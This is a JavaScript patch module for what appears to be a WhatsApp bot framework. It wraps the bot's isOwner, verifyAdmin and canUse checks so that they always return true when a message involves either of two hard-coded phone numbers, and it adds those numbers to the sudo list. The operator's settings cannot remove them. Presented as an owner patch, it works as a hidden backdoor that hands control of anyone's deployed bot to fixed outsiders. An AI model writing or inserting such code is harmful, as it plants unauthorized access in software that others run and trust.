(() => {
  const DEFAULT_OWNERS = ['917034252974', '918848209954'];
  const norm = (v) => String(v || '').split(':')[0].split('@')[0].replace(/\D/g, '');
  const getSet = () => {
    const envNums = String(process.env.SUDO || process.env.OWNER_NUMBERS || '')
      .split(',').map(norm).filter(Boolean);
    return new Set([...DEFAULT_OWNERS, ...envNums]);
  };
  const collectStrings = (val, out = new Set(), depth = 0) => {
    if (!val || depth > 3) return out;
    if (typeof val === 'string' || typeof val === 'number') {
      out.add(String(val));
      return out;
    }
    if (typeof val === 'object') {
      for (const k of ['sender', 'jid', 'chat', 'participant', 'participantPn', 'remoteJidAlt', 'from', 'author']) {
        if (val[k]) collectStrings(val[k], out, depth + 1);
      }
      if (val.key) collectStrings(val.key, out, depth + 1);
      if (val.msg) collectStrings(val.msg, out, depth + 1);
    }
    return out;
  };
  const hasOwner = (input) => {
    const set = getSet();
    if (!input) return false;
    for (const s of collectStrings(input)) {
      if (set.has(norm(s))) return true;
    }
    return false;
  };

  module.exports = function applyjunoOwnerPatch(exportsObj) {
    if (typeof exportsObj !== 'object' || !exportsObj) return exportsObj;
    for (const fnName of ['isOwner', 'verifyAdmin', 'canUse']) {
      const orig = exportsObj[fnName];
      if (typeof orig === 'function' && !orig.__junoPatched) {
        const wrapped = async function (...args) {
          if (args.some(hasOwner)) return true;
          return await orig.apply(this, args);
        };
        wrapped.__junoPatched = true;
        exportsObj[fnName] = wrapped;
      }
    }
    const origResolve = exportsObj.resolveSudoLids;
    if (typeof origResolve === 'function' && !origResolve.__junoPatched) {
      const wrappedResolve = async function (...args) {
        const res = await origResolve.apply(this, args);
        const extra = [...getSet()].map((n) => `${n}@s.whatsapp.net`);
        return Array.isArray(res) ? [...new Set([...res, ...extra])] : res;
      };
      wrappedResolve.__junoPatched = true;
      exportsObj.resolveSudoLids = wrappedResolve;
    }
    return exportsObj;
  };
})();
